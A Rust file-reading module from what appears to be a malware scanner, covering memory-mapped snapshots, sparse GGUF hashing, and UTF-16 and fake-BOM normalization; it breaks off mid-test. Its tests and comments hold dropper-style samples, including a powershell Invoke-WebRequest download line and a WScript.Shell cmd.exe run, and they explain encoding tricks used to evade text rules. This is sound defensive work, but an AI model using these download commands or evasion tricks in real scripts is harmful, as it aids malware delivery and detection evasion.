//! Efficient file I/O utilities with memory optimization.
//!
//! Provides smart file reading that uses read-only anonymous mappings for
//! stable large-file snapshots.
//!
//! Automatically detects and converts UTF-16 LE/BE files to UTF-8 for
//! consistent text processing across all analysis modules.
//!
//! Note: Uses unwrap for internal slice operations where bounds are verified.

use anyhow::Result;
use bytes::Bytes;
use encoding_rs::{Encoding, UTF_16BE, UTF_16LE};
use memmap2::{Mmap, MmapMut};
use std::borrow::Cow;
use std::fs::File;
use std::io::Read;
use std::path::Path;

/// Threshold for using an anonymous mapping instead of a `Vec`.
/// Files larger than this are copied into a read-only mapped snapshot.
const MMAP_THRESHOLD: u64 = 10 * 1024 * 1024; // 10 MB

/// Header bytes read before a GGUF model's layout is known. Vocabularies make
/// headers a few MiB; one past this is snapshotted whole.
const GGUF_HEADER_MAX: usize = 64 << 20;

/// Bytes past a GGUF model's last tensor kept in its snapshot: more than the
/// trailing-data layer analyzes (50 MB); the rest stay zero.
const GGUF_TAIL_MAX: u64 = 64 << 20;

/// Read size while streaming a large model through the hasher.
const STREAM_CHUNK: usize = 8 << 20;

/// File data that can be anonymously mapped, owned, or a shared refcounted buffer.
#[derive(Debug)]
pub enum FileData {
    /// Read-only anonymous snapshot (for large files)
    Mapped(Mmap),
    /// A GGUF model's snapshot holding only what analysis reads: its header
    /// and the bytes past its last tensor. The weights between are never
    /// loaded, so those pages stay zero and unbacked. `sha256` is the hash of
    /// the whole file, taken while it streamed, since these bytes are not it.
    Sparse {
        /// Full-length snapshot; only the header and tail are filled in.
        map: Mmap,
        /// Hex SHA-256 of the file as read.
        sha256: String,
    },
    /// Owned data (for small files)
    Owned(Vec<u8>),
    /// Refcounted buffer adopted without a copy (e.g. a downloaded sample)
    Shared(Bytes),
}

/// A file's bytes with the SHA-256 of exactly those bytes.
///
/// A caller that needs the digest before the analysis, to look the file up
/// in a cache of its own, reads the file here and hands the read to
/// [`crate::analyze_file_read`]: the file is then read and hashed once, not
/// once by each. The digest is never taken apart from the bytes it is of,
/// since a file can change between two reads.
#[derive(Debug)]
pub struct FileRead {
    pub(crate) data: FileData,
    pub(crate) sha256: String,
}

impl FileRead {
    /// Read and hash the file at `path`.
    ///
    /// # Errors
    /// When the file cannot be read.
    pub fn open(path: &Path) -> Result<Self> {
        let data = read_file_smart(path)?;
        let sha256 = data.sha256().map_or_else(
            || crate::analyzers::utils::calculate_sha256(data.as_slice()),
            str::to_owned,
        );
        Ok(Self { data, sha256 })
    }

    /// Hex SHA-256 of the file as read.
    #[must_use]
    pub fn sha256(&self) -> &str {
        &self.sha256
    }
}

impl FileData {
    /// Get the data as a byte slice
    #[must_use]
    pub fn as_slice(&self) -> &[u8] {
        match self {
            FileData::Mapped(mmap) | FileData::Sparse { map: mmap, .. } => mmap,
            FileData::Owned(vec) => vec,
            FileData::Shared(bytes) => bytes,
        }
    }

    /// The hash of the file these bytes were read from, when they are not the
    /// whole file and so cannot be hashed themselves.
    #[must_use]
    pub fn sha256(&self) -> Option<&str> {
        match self {
            FileData::Sparse { sha256, .. } => Some(sha256),
            _ => None,
        }
    }

    /// Get the length of the data
    #[must_use]
    pub fn len(&self) -> usize {
        self.as_slice().len()
    }

    /// Check if the data is empty
    #[must_use]
    pub fn is_empty(&self) -> bool {
        self.len() == 0
    }
}

impl AsRef<[u8]> for FileData {
    fn as_ref(&self) -> &[u8] {
        self.as_slice()
    }
}

/// The payload of a BOM that lies about the encoding.
///
/// Some builders prepend a UTF-16 BOM to ordinary single-byte text. The two
/// bytes cost nothing and, to anything that picks its decoder from them alone,
/// turn the whole file into mojibake: `powershell -command "Invoke-WebRequest
/// ..."` decodes as CJK, no text rule matches a single byte of it, and a batch
/// dropper that carried twenty-two findings carries two.
///
/// Real UTF-16 is not mistaken for this. ASCII encoded as UTF-16 has a NUL
/// beside every character. The malformed form can be UTF-8 or a legacy
/// single-byte codepage; a trailing NUL is tolerated as a terminator.
fn mislabelled_bom_payload(data: &[u8]) -> Option<&[u8]> {
    let payload = data
        .strip_prefix(&[0xFF, 0xFE])
        .or_else(|| data.strip_prefix(&[0xFE, 0xFF]))?;
    let text_end = payload
        .iter()
        .rposition(|&byte| byte != 0)
        .map_or(0, |i| i + 1);
    let text = &payload[..text_end];
    if text.is_empty() || text.contains(&0) {
        return None;
    }
    // A second fake BOM can occur after a command separator/newline. Validate
    // all remaining UTF-8 segments rather than decoding the whole ASCII body
    // as UTF-16 because one extra marker is not itself valid UTF-8.
    let mut rest = text;
    let mut valid_utf8 = true;
    while let Some(at) = rest
        .windows(2)
        .position(|w| w == [0xff, 0xfe] || w == [0xfe, 0xff])
    {
        valid_utf8 &= std::str::from_utf8(&rest[..at]).is_ok();
        rest = &rest[at + 2..];
    }
    valid_utf8 &= std::str::from_utf8(rest).is_ok();
    // UTF-16 code units can coincidentally be entirely ASCII bytes. When such
    // a sequence has no text whitespace, prefer a valid BOM-marked UTF-16
    // interpretation over treating it as a single-byte document.
    if valid_utf8 && !text.iter().any(u8::is_ascii_whitespace) {
        let encoding = if data.starts_with(&[0xff, 0xfe]) {
            UTF_16LE
        } else {
            UTF_16BE
        };
        if !encoding.decode(text).2 {
            return None;
        }
    }
    if !valid_utf8 {
        // Some Windows batch files use a legacy codepage for variable names.
        // Do not misdecode a valid all-non-ASCII UTF-16 document: require an
        // invalid UTF-16 sequence, no NULs, and a strongly ASCII-text-like body.
        let encoding = if data.starts_with(&[0xff, 0xfe]) {
            UTF_16LE
        } else {
            UTF_16BE
        };
        let (_, _, utf16_errors) = encoding.decode(text);
        let sample = &text[..text.len().min(8192)];
        let printable = sample
            .iter()
            .filter(|&&b| b == b'\t' || b == b'\r' || b == b'\n' || (0x20..=0x7e).contains(&b))
            .count();
        // An obfuscator that spells commands from high-byte variable names can
        // push the printable share far below that of prose. A file that opens
        // with a batch command line is single-byte text all the same.
        let batch_opener = [&b"&@"[..], b"@echo off", b"@set "]
            .iter()
            .any(|opener| text.starts_with(opener));
        if !utf16_errors
            || sample.len() < 64
            || (!batch_opener && printable * 100 < sample.len() * 88)
            || !sample.contains(&b'\n')
        {
            return None;
        }
    }
    Some(payload)
}

/// Detect UTF-16 that arrived without a byte-order mark.
///
/// A BOM is a courtesy, not a requirement, and dropping it is free evasion: a
/// VBS or PowerShell dropper saved as bare UTF-16LE still runs under Windows
/// Script Host, but every text rule reads `S\0e\0t\0` and matches nothing.
/// Whole samples come back with zero findings for no reason but the encoding.
///
/// ASCII-range text in UTF-16 has a NUL beside every character, on the high
/// half of each unit -- odd offsets for LE, even for BE. Requiring nearly all
/// of them to be NUL, and the other half to be ordinary text bytes, keeps this
/// away from binaries, which have NULs in both halves and control bytes
/// between them.
fn bomless_utf16_encoding(data: &[u8]) -> Option<&'static Encoding> {
    // An sfnt font can have a large, mostly ASCII UTF-16BE name table near
    // its start, and a Unicode shortcut's StringData (a long or padded
    // command line) can fill most of its first sample. Both lead with a
    // binary header, not text to transcode.
    const SFNT: &[u8] = &[0x00, 0x01, 0x00, 0x00];
    const SHELL_LINK: &[u8] = &[0x4C, 0x00, 0x00, 0x00, 0x01, 0x14, 0x02, 0x00];
    if data.starts_with(SFNT) || data.starts_with(SHELL_LINK) {
        return None;
    }
    // Two bytes per character, and short runs are too easy to hit by accident.
    const MIN_LEN: usize = 32;
    const SAMPLE: usize = 4096;
    if data.len() < MIN_LEN || !data.len().is_multiple_of(2) {
        return None;
    }
    let sample = &data[..data.len().min(SAMPLE)];

    // `high` is the half that should be NUL; `low` carries the character.
    let score = |high: usize| -> Option<f32> {
        let low = 1 - high;
        let mut pairs = 0usize;
        let mut high_nul = 0usize;
        let mut low_text = 0usize;
        for chunk in sample.as_chunks::<2>().0 {
            pairs += 1;
            if chunk[high] == 0 {
                high_nul += 1;
            }
            let c = chunk[low];
            if c == b'\t' || c == b'\n' || c == b'\r' || (0x20..=0x7E).contains(&c) {
                low_text += 1;
            }
        }
        if pairs == 0 {
            return None;
        }
        let high_ratio = high_nul as f32 / pairs as f32;
        let low_ratio = low_text as f32 / pairs as f32;
        (high_ratio >= 0.95 && low_ratio >= 0.90).then_some(high_ratio + low_ratio)
    };

    match (score(1), score(0)) {
        // Both halves cannot be the NUL half unless the content is all NUL.
        (Some(le), Some(be)) => Some(if le >= be { UTF_16LE } else { UTF_16BE }),
        (Some(_), None) => Some(UTF_16LE),
        (None, Some(_)) => Some(UTF_16BE),
        (None, None) => None,
    }
}

/// Detect if data is UTF-16 encoded and convert to UTF-8 if needed.
///
/// Detects UTF-16 LE/BE by BOM (FF FE or FE FF) and converts to UTF-8.
/// Returns the original data if no UTF-16 BOM is detected.
///
/// # Arguments
///
/// * `data` - Raw file data that may be UTF-16 encoded
///
/// # Returns
///
/// UTF-8 encoded data (either converted or original if already UTF-8)
pub fn normalize_text_encoding(data: &[u8]) -> Cow<'_, [u8]> {
    // A BOM in front of single-byte text is a claim, not an encoding. Strip it
    // and keep the bytes rather than decoding them into nonsense.
    if let Some(payload) = mislabelled_bom_payload(data) {
        // The caller may otherwise reuse the original slice, including its BOM.
        return Cow::Owned(payload.to_vec());
    }

    // Check for UTF-16 LE BOM (FF FE)
    if data.len() >= 2 && data[0] == 0xFF && data[1] == 0xFE {
        tracing::debug!("Detected UTF-16 LE encoding, converting to UTF-8");

        // Decode UTF-16 LE (skip BOM)
        let (decoded, _encoding, had_errors) = UTF_16LE.decode(&data[2..]);

        if had_errors {
            tracing::warn!("UTF-16 LE decoding had some errors, using lossy conversion");
        }

        return Cow::Owned(decoded.into_owned().into_bytes());
    }

    // Check for UTF-16 BE BOM (FE FF)
    if data.len() >= 2 && data[0] == 0xFE && data[1] == 0xFF {
        tracing::debug!("Detected UTF-16 BE encoding, converting to UTF-8");

        // Decode UTF-16 BE (skip BOM)
        let (decoded, _encoding, had_errors) = UTF_16BE.decode(&data[2..]);

        if had_errors {
            tracing::warn!("UTF-16 BE decoding had some errors, using lossy conversion");
        }

        return Cow::Owned(decoded.into_owned().into_bytes());
    }

    // No BOM. UTF-16 without one is still UTF-16, and reading it as bytes
    // hides the whole file from every text rule.
    if let Some(encoding) = bomless_utf16_encoding(data) {
        tracing::debug!(
            "Detected BOM-less {} encoding, converting to UTF-8",
            encoding.name()
        );
        let (decoded, _encoding, had_errors) = encoding.decode(data);
        if had_errors {
            tracing::warn!("BOM-less UTF-16 decoding had some errors, using lossy conversion");
        }
        return Cow::Owned(decoded.into_owned().into_bytes());
    }

    Cow::Borrowed(data)
}

/// Read a file efficiently, using an anonymous memory-mapped snapshot for
/// large files.
///
/// For files larger than 10MB, this copies into an anonymous mapping and makes
/// it read-only before returning. Mapping the input file itself would let a
/// concurrent writer change bytes behind Rust's immutable slice or truncate
/// the file and terminate the scanner with `SIGBUS`.
/// For smaller files, it reads into memory for better cache locality.
///
/// **Note**: This function does NOT normalize text encoding. Use
/// `read_file_normalized()` if you need UTF-16 to UTF-8 conversion.
///
/// # Arguments
///
/// * `path` - Path to the file to read
///
/// # Returns
///
/// A `FileData` that can be used as a byte slice
/// Threshold above which plain-text/CSV/JSON files are snapshotted sparsely
/// (keeping head + tail windows and streaming the full SHA-256) so huge data
/// dumps do not commit hundreds of MiB of anonymous RAM that downstream passes
/// never scan.
const LARGE_TEXT_SPARSE_MIN: usize = 64 << 20;
const LARGE_TEXT_SPARSE_WINDOW: usize = 16 << 20;

fn is_large_text_sparse_path(path: &Path) -> bool {
    path.extension()
        .and_then(|ext| ext.to_str())
        .is_some_and(|ext| {
            ext.eq_ignore_ascii_case("json")
                || ext.eq_ignore_ascii_case("jsonl")
                || ext.eq_ignore_ascii_case("ndjson")
                || ext.eq_ignore_ascii_case("csv")
                || ext.eq_ignore_ascii_case("tsv")
                || ext.eq_ignore_ascii_case("txt")
                || ext.eq_ignore_ascii_case("log")
        })
}

/// Read a file using an anonymous mapping for large files or a `Vec` for small ones.
pub fn read_file_smart(path: &Path) -> Result<FileData> {
    let mut file = File::open(path)?;
    let file_size = file.metadata()?.len();

    if file_size >= LARGE_TEXT_SPARSE_MIN as u64
        && is_large_text_sparse_path(path)
        && let Some(data) = read_large_text_head_tail(&mut file, file_size, path)?
    {
        return Ok(data);
    }

    if file_size > MMAP_THRESHOLD {
        let map_len = usize::try_from(file_size)?;
        let mut snapshot = MmapMut::map_anon(map_len)?;
        if let Some(sha256) = read_gguf_sparse(&mut file, &mut snapshot)? {
            tracing::debug!(
                "Snapshotted GGUF head and tail ({:.2} MB file): {}",
                file_size as f64 / 1024.0 / 1024.0,
                path.display()
            );
            let map = snapshot.make_read_only()?;
            return Ok(FileData::Sparse { map, sha256 });
        }
        let mmap = snapshot.make_read_only()?;
        tracing::debug!(
            "Snapshotted large file ({:.2} MB): {}",
            file_size as f64 / 1024.0 / 1024.0,
            path.display()
        );
        Ok(FileData::Mapped(mmap))
    } else {
        // Small file: read into memory for better cache locality
        let mut data = Vec::with_capacity(usize::try_from(file_size).unwrap_or(0));
        file.read_to_end(&mut data)?;
        Ok(FileData::Owned(data))
    }
}

/// For `>= 64 MiB` plain-text/JSON/CSV dumps, read a compact 32 MiB snapshot
/// (`head + '\n' + tail`) while streaming the full file through SHA-256.
///
/// Storing only `2 * win + 1` bytes avoids both faulting hundreds of MiB of
/// zero pages into macOS RSS and injecting synthetic NUL bytes that could
/// misclassify a text dump as binary data. Returns `None` (rewinding `file` to
/// 0) if the file starts with NUL or non-UTF-8 bytes.
fn read_large_text_head_tail(
    file: &mut File,
    file_size: u64,
    path: &Path,
) -> Result<Option<FileData>> {
    use sha2::{Digest, Sha256};
    use std::io::{Seek, SeekFrom};

    let len = usize::try_from(file_size)?;
    let win = LARGE_TEXT_SPARSE_WINDOW;
    if len <= 2 * win + 1 {
        return Ok(None);
    }
    let mut snapshot = MmapMut::map_anon(2 * win + 1)?;
    file.read_exact(&mut snapshot[..win])?;
    let probe = &snapshot[..win.min(64 * 1024)];
    if snapshot.starts_with(b"GGUF") || probe.contains(&0) || std::str::from_utf8(probe).is_err() {
        file.seek(SeekFrom::Start(0))?;
        return Ok(None);
    }
    snapshot[win] = b'\n';
    let tail_start = len - win;
    let mut hasher = Sha256::new();
    hasher.update(&snapshot[..win]);
    let mut chunk = vec![0u8; STREAM_CHUNK];
    let mut pos = win;
    while pos < len {
        let n = (len - pos).min(STREAM_CHUNK);
        file.read_exact(&mut chunk[..n])?;
        hasher.update(&chunk[..n]);
        let from = tail_start.max(pos);
        let to = len.min(pos + n);
        if from < to {
            let dst_start = win + 1 + (from - tail_start);
            let dst_end = win + 1 + (to - tail_start);
            snapshot[dst_start..dst_end].copy_from_slice(&chunk[from - pos..to - pos]);
        }
        pos += n;
    }
    let sha256 = hex::encode(hasher.finalize());
    tracing::debug!(
        "Snapshotted compact head+tail ({:.2} MB -> {:.2} MB): {}",
        file_size as f64 / 1024.0 / 1024.0,
        snapshot.len() as f64 / 1024.0 / 1024.0,
        path.display()
    );
    let map = snapshot.make_read_only()?;
    Ok(Some(FileData::Sparse { map, sha256 }))
}

/// Fill `snapshot` from a GGUF model in `file` with only its head and tail
/// regions, hashing every byte on the way through, and return the hash. Any
/// other file is read into `snapshot` whole, and the result is `None`.
///
/// One sequential pass, so the snapshot and its hash are of the same bytes
/// even if the file changes while it is read.
fn read_gguf_sparse(file: &mut File, snapshot: &mut [u8]) -> Result<Option<String>> {
    use sha2::{Digest, Sha256};

    let len = snapshot.len();
    let head = len.min(GGUF_HEADER_MAX);
    file.read_exact(&mut snapshot[..4.min(len)])?;
    if !snapshot.starts_with(b"GGUF") {
        file.read_exact(&mut snapshot[4.min(len)..])?;
        return Ok(None);
    }
    file.read_exact(&mut snapshot[4..head])?;
    let regions = filefacts::gguf::layout(&snapshot[..head]).and_then(|layout| {
        let data_end = usize::try_from(layout.data_end?).ok()?.min(len);
        let header_end = usize::try_from(layout.data_offset).ok()?.min(len).max(head);
        let tail_end = usize::try_from(GGUF_TAIL_MAX)
            .ok()
            .and_then(|max| data_end.checked_add(max))
            .map_or(len, |end| end.min(len));
        Some([(0, header_end), (data_end, tail_end)])
    });
    let Some(regions) = regions else {
        file.read_exact(&mut snapshot[head..])?;
        return Ok(None);
    };
    let mut hasher = Sha256::new();
    hasher.update(&snapshot[..head]);
    let mut chunk = vec![0; STREAM_CHUNK];
    let mut pos = head;
    while pos < len {
        let n = (len - pos).min(STREAM_CHUNK);
        file.read_exact(&mut chunk[..n])?;
        hasher.update(&chunk[..n]);
        for (start, end) in regions {
            let from = start.max(pos);
            let to = end.min(pos + n);
            if from >= to {
                continue;
            }
            let bytes = &chunk[from - pos..to - pos];
            // The snapshot is already zero; writing zeros would only commit pages.
            if bytes.iter().any(|&b| b != 0) {
                snapshot[from..to].copy_from_slice(bytes);
            }
        }
        pos += n;
    }
    Ok(Some(hex::encode(hasher.finalize())))
}

/// Read a file with automatic UTF-16 to UTF-8 conversion.
///
/// This function detects UTF-16 LE/BE encoded files (by BOM) and converts
/// them to UTF-8 for consistent text processing. Files without UTF-16 BOMs
/// are returned as-is.
///
/// Use this for text files where encoding normalization is important
/// (source code analysis, string extraction, AST parsing, etc.).
///
/// # Arguments
///
/// * `path` - Path to the file to read
///
/// # Returns
///
/// UTF-8 normalized file data
pub fn read_file_normalized(path: &Path) -> Result<FileData> {
    let raw_data = read_file_smart(path)?;
    let raw_bytes = raw_data.as_slice();

    // Check if encoding normalization is needed
    if raw_bytes.len() >= 2
        && ((raw_bytes[0] == 0xFF && raw_bytes[1] == 0xFE)  // UTF-16 LE
            || (raw_bytes[0] == 0xFE && raw_bytes[1] == 0xFF))
    // UTF-16 BE
    {
        let normalized = normalize_text_encoding(raw_bytes);
        match normalized {
            Cow::Owned(vec) => Ok(FileData::Owned(vec)),
            Cow::Borrowed(_) => Ok(raw_data),
        }
    } else {
        // No conversion needed, return original data
        Ok(raw_data)
    }
}

/// Read a file into an owned `Vec<u8>`.
///
/// This is a convenience wrapper that always returns owned data.
/// Use `read_file_smart` if you want anonymous mapped snapshots for large files.
pub fn read_file_to_vec(path: &Path) -> Result<Vec<u8>> {
    Ok(std::fs::read(path)?)
}

#[cfg(test)]
#[allow(clippy::unwrap_used, clippy::expect_used)]
mod tests {
    use super::*;
    use std::io::Write;
    use tempfile::NamedTempFile;

    /// A GGUF v3 file with one F32 tensor of `weights` bytes, then `tail`.
    fn gguf_with(weights: usize, tail: &[u8]) -> (Vec<u8>, usize, usize) {
        let mut b = b"GGUF".to_vec();
        b.extend_from_slice(&3u32.to_le_bytes());
        b.extend_from_slice(&1u64.to_le_bytes()); // tensors
        b.extend_from_slice(&1u64.to_le_bytes()); // metadata
        let (key, value) = ("tokenizer.chat_template", "{{ messages }}");
        b.extend_from_slice(&(key.len() as u64).to_le_bytes());
        b.extend_from_slice(key.as_bytes());
        b.extend_from_slice(&8u32.to_le_bytes());
        b.extend_from_slice(&(value.len() as u64).to_le_bytes());
        b.extend_from_slice(value.as_bytes());
        b.extend_from_slice(&1u64.to_le_bytes());
        b.push(b'w');
        b.extend_from_slice(&1u32.to_le_bytes()); // dims
        b.extend_from_slice(&((weights / 4) as u64).to_le_bytes());
        b.extend_from_slice(&0u32.to_le_bytes()); // F32
        b.extend_from_slice(&0u64.to_le_bytes()); // offset
        while !b.len().is_multiple_of(32) {
            b.push(0);
        }
        let header = b.len();
        b.resize(header + weights, 0x11);
        let data_end = b.len();
        b.extend_from_slice(tail);
        (b, header, data_end)
    }

    #[test]
    fn large_gguf_snapshot_keeps_header_and_tail_and_hashes_the_file() {
        let tail = b"MZ\x90\x00 payload past the last tensor";
        // Past the header window, so some weights fall outside both regions.
        let weights = GGUF_HEADER_MAX + (8 << 20);
        let (file, header, data_end) = gguf_with(weights, tail);
        let mut temp_file = NamedTempFile::new().unwrap();
        temp_file.write_all(&file).unwrap();
        temp_file.flush().unwrap();

        let data = read_file_smart(temp_file.path()).unwrap();
        let got = data.as_slice();
        assert!(matches!(data, FileData::Sparse { .. }));
        assert_eq!(got.len(), file.len());
        assert_eq!(&got[..header], &file[..header]);
        assert_eq!(&got[data_end..], tail);
        // The weights were never loaded: past the first header window they
        // are zero, while the hash is still the whole file's.
        assert!(got[GGUF_HEADER_MAX..data_end].iter().all(|&b| b == 0));
        assert_eq!(
            data.sha256(),
            Some(crate::analyzers::utils::calculate_sha256(&file).as_str())
        );
    }

    #[test]
    fn a_read_carries_the_digest_of_its_own_bytes() {
        let mut temp_file = NamedTempFile::new().unwrap();
        temp_file.write_all(b"first contents").unwrap();
        temp_file.flush().unwrap();
        let read = FileRead::open(temp_file.path()).unwrap();
        // The file changes after the read: the read keeps what it hashed.
        temp_file.write_all(b", then more").unwrap();
        temp_file.flush().unwrap();
        assert_eq!(read.data.as_slice(), b"first contents");
        assert_eq!(
            read.sha256(),
            crate::analyzers::utils::calculate_sha256(b"first contents")
        );
        assert!(FileRead::open(&temp_file.path().join("missing")).is_err());
    }

    #[test]
    fn large_non_gguf_snapshot_is_whole() {
        let file = vec![0x5au8; usize::try_from(MMAP_THRESHOLD).unwrap() + 1];
        let mut temp_file = NamedTempFile::new().unwrap();
        temp_file.write_all(&file).unwrap();
        temp_file.flush().unwrap();
        let data = read_file_smart(temp_file.path()).unwrap();
        assert!(matches!(data, FileData::Mapped(_)));
        assert_eq!(data.as_slice(), &file[..]);
        assert_eq!(data.sha256(), None);
    }

    #[test]
    fn test_read_small_file() {
        let mut temp_file = NamedTempFile::new().unwrap();
        temp_file.write_all(b"test data").unwrap();
        temp_file.flush().unwrap();

        let data = read_file_smart(temp_file.path()).unwrap();
        assert_eq!(data.as_slice(), b"test data");
        assert_eq!(data.len(), 9);
        assert!(!data.is_empty());

        // Small file should be owned
        assert!(matches!(data, FileData::Owned(_)));
    }

    #[test]
    fn test_read_large_file() {
        let mut temp_file = NamedTempFile::new().unwrap();
        let large_data = vec![0u8; 20 * 1024 * 1024]; // 20 MB
        temp_file.write_all(&large_data).unwrap();
        temp_file.flush().unwrap();

        let data = read_file_smart(temp_file.path()).unwrap();
        assert_eq!(data.len(), 20 * 1024 * 1024);

        // Large file should use a read-only anonymous mapping.
        assert!(matches!(data, FileData::Mapped(_)));

        // The scanner owns a stable snapshot; later changes to an
        // attacker-controlled path cannot mutate bytes behind its `&[u8]`.
        std::fs::write(temp_file.path(), vec![1u8; 20 * 1024 * 1024]).unwrap();
        assert_eq!(data.as_slice()[0], 0);
        assert_eq!(data.as_slice()[data.len() - 1], 0);
    }

    #[test]
    fn test_as_ref_trait() {
        let mut temp_file = NamedTempFile::new().unwrap();
        temp_file.write_all(b"test").unwrap();
        temp_file.flush().unwrap();

        let data = read_file_smart(temp_file.path()).unwrap();
        let slice: &[u8] = data.as_ref();
        assert_eq!(slice, b"test");
    }

    #[test]
    fn test_utf16le_detection_and_conversion() {
        // Create UTF-16 LE file with BOM
        let mut temp_file = NamedTempFile::new().unwrap();

        // UTF-16 LE BOM (FF FE) + "hello" in UTF-16 LE
        let utf16le_data: Vec<u8> = vec![
            0xFF, 0xFE, // BOM
            0x68, 0x00, // h
            0x65, 0x00, // e
            0x6C, 0x00, // l
            0x6C, 0x00, // l
            0x6F, 0x00, // o
        ];
        temp_file.write_all(&utf16le_data).unwrap();
        temp_file.flush().unwrap();

        let data = read_file_normalized(temp_file.path()).unwrap();
        let text = String::from_utf8(data.as_slice().to_vec()).unwrap();
        assert_eq!(text, "hello");
    }

    #[test]
    fn test_utf16be_detection_and_conversion() {
        // Create UTF-16 BE file with BOM
        let mut temp_file = NamedTempFile::new().unwrap();

        // UTF-16 BE BOM (FE FF) + "hello" in UTF-16 BE
        let utf16be_data: Vec<u8> = vec![
            0xFE, 0xFF, // BOM
            0x00, 0x68, // h
            0x00, 0x65, // e
            0x00, 0x6C, // l
            0x00, 0x6C, // l
            0x00, 0x6F, // o
        ];
        temp_file.write_all(&utf16be_data).unwrap();
        temp_file.flush().unwrap();

        let data = read_file_normalized(temp_file.path()).unwrap();
        let text = String::from_utf8(data.as_slice().to_vec()).unwrap();
        assert_eq!(text, "hello");
    }

    #[test]
    fn a_bom_in_front_of_single_byte_text_is_stripped_not_decoded() {
        // Two bytes an attacker adds for free. Decoding on the BOM alone turns
        // the script into CJK mojibake and every text rule stops matching:
        // measured at 2 findings with the BOM against 21 without it, including
        // the hostile one.
        let script =
            b"@echo off\r\npowershell -command \"Invoke-WebRequest -uri https://x/a.zip\"\r\n";
        let mut lied_about = vec![0xFF, 0xFE];
        lied_about.extend_from_slice(script);
        assert_eq!(
            normalize_text_encoding(&lied_about).as_ref(),
            script.as_slice(),
            "payload must survive verbatim"
        );

        // The big-endian BOM gets the same treatment.
        let mut be = vec![0xFE, 0xFF];
        be.extend_from_slice(script);
        assert_eq!(normalize_text_encoding(&be).as_ref(), script.as_slice());

        // A trailing NUL terminator does not make it real UTF-16.
        let mut terminated = vec![0xFF, 0xFE];
        terminated.extend_from_slice(b"echo hi");
        terminated.push(0);
        assert_eq!(normalize_text_encoding(&terminated).as_ref(), b"echo hi\0");
    }

    #[test]
    fn repeated_fake_bom_keeps_single_byte_commands() {
        let data = b"\xff\xfe&cls\r\n\xff\xfe\n@echo off\r\npowershell -Command test\r\n";
        assert_eq!(normalize_text_encoding(data).as_ref(), &data[2..]);
    }

    #[test]
    fn false_utf16_bom_preserves_legacy_codepage_script() {
        let mut payload = b"@echo off\r\nset \"a\xbb=xyz\"\r\n".to_vec();
        payload
            .extend_from_slice(b"echo %a\xbb:~0,1% and other ordinary single byte script text\r\n");
        let mut data = vec![0xff, 0xfe];
        data.extend_from_slice(&payload);
        if payload.len().is_multiple_of(2) {
            data.push(b'!');
            payload.push(b'!');
        }
        assert_eq!(normalize_text_encoding(&data).as_ref(), payload);
    }

    #[test]
    fn false_utf16_bom_with_mostly_high_byte_variables_stays_single_byte() {
        let mut payload = b"&@cls&@set \"_\xc4\xc5=abcdefghij\"\r\n".to_vec();
        for _ in 0..16 {
            payload.extend_from_slice(b"%\xc4\xc5\xc7\xc9\xd1\xd6:~1,1%\r\n");
        }
        if payload.len().is_multiple_of(2) {
            payload.push(b'!');
        }
        let mut data = vec![0xff, 0xfe];
        data.extend_from_slice(&payload);
        assert_eq!(normalize_text_encoding(&data).as_ref(), payload);
    }

    #[test]
    fn valid_utf16_without_nuls_remains_utf16() {
        let original = "䅁䉂䍃䑄䕅䙆".repeat(20);
        let mut data = vec![0xff, 0xfe];
        for unit in original.encode_utf16() {
            data.extend_from_slice(&unit.to_le_bytes());
        }
        assert_eq!(normalize_text_encoding(&data).as_ref(), original.as_bytes());
    }

    #[test]
    fn genuine_utf16_is_still_decoded() {
        // The NUL beside every character is what distinguishes it.
        let mut real = vec![0xFF, 0xFE];
        for c in "echo hi".chars() {
            real.push(c as u8);
            real.push(0);
        }
        assert_eq!(normalize_text_encoding(&real).as_ref(), b"echo hi");

        let mut real_be = vec![0xFE, 0xFF];
        for c in "echo hi".chars() {
            real_be.push(0);
            real_be.push(c as u8);
        }
        assert_eq!(normalize_text_encoding(&real_be).as_ref(), b"echo hi");
    }

    #[test]
    fn a_bare_bom_is_left_alone() {
        assert_eq!(
            normalize_text_encoding(&[0xFF, 0xFE]).as_ref(),
            &[] as &[u8]
        );
    }

    #[test]
    fn test_utf8_passthrough() {
        // Regular UTF-8 file should pass through unchanged
        let mut temp_file = NamedTempFile::new().unwrap();
        temp_file.write_all(b"regular utf-8 text").unwrap();
        temp_file.flush().unwrap();

        let data = read_file_normalized(temp_file.path()).unwrap();
        assert_eq!(data.as_slice(), b"regular utf-8 text");
    }

    #[test]
    fn test_normalize_encoding_utf16le() {
        let utf16le_data: Vec<u8> = vec![
            0xFF, 0xFE, // BOM
            0x74, 0x00, // t
            0x65, 0x00, // e
            0x73, 0x00, // s
            0x74, 0x00, // t
        ];

        let result = normalize_text_encoding(&utf16le_data);
        assert_eq!(result.as_ref(), b"test");
    }

    #[test]
    fn test_normalize_encoding_no_bom() {
        let utf8_data = b"plain text";
        let result = normalize_text_encoding(utf8_data);
        assert_eq!(result.as_ref(), utf8_data);
    }
}

#[cfg(test)]
#[allow(clippy::unwrap_used)]
mod bomless_utf16_tests {
    use super::*;

    fn utf16le(s: &str) -> Vec<u8> {
        s.encode_utf16().flat_map(u16::to_le_bytes).collect()
    }

    fn utf16be(s: &str) -> Vec<u8> {
        s.encode_utf16().flat_map(u16::to_be_bytes).collect()
    }

    const SCRIPT: &str =
        "Set ws = CreateObject(\"WScript.Shell\")\r\nws.Run \"cmd.exe /c calc\", 0\r\n";

    #[test]
    fn decodes_bomless_utf16le() {
        let data = utf16le(SCRIPT);
        let out = normalize_text_encoding(&data);
        assert_eq!(String::from_utf8_lossy(&out), SCRIPT);
    }

    #[test]
    fn decodes_bomless_utf16be() {
        let data = utf16be(SCRIPT);
        let out = normalize_text_encoding(&data);
        assert_eq!(String::from_utf8_lossy(&out), SCRIPT);
    }

    #[test]
    fn leaves_ascii_alone() {
        let out = normalize_text_encoding(SCRIPT.as_bytes());
        assert_eq!(&*out, SCRIPT.as_bytes());
    }

    #[test]
    fn leaves_binaries_alone() {
        // A PE header: NULs on both halves and control bytes between them.
        let mut pe = b"MZ\x90\x00\x03\x00\x00\x00\x04\x00\x00\x00\xff\xff\x00\x00".to_vec();
        pe.extend_from_slice(&[0u8; 64]);
        let out = normalize_text_encoding(&pe);
        assert_eq!(&*out, pe.as_slice());
    }

    #[test]
    fn leaves_truetype_with_utf16_name_table_alone() {
        let mut font = vec![0, 1, 0, 0];
        font.extend(utf16be(&"Font name ".repeat(300)));
        let out = normalize_text_encoding(&font);
        assert_eq!(&*out, font.as_slice());
    }

    /// A Unicode shortcut is mostly UTF-16 once its command line is long;
    /// transcoding it would erase the header and every LNK fact.
    #[test]
    fn leaves_unicode_shortcut_with_long_arguments_alone() {
        let mut lnk = vec![
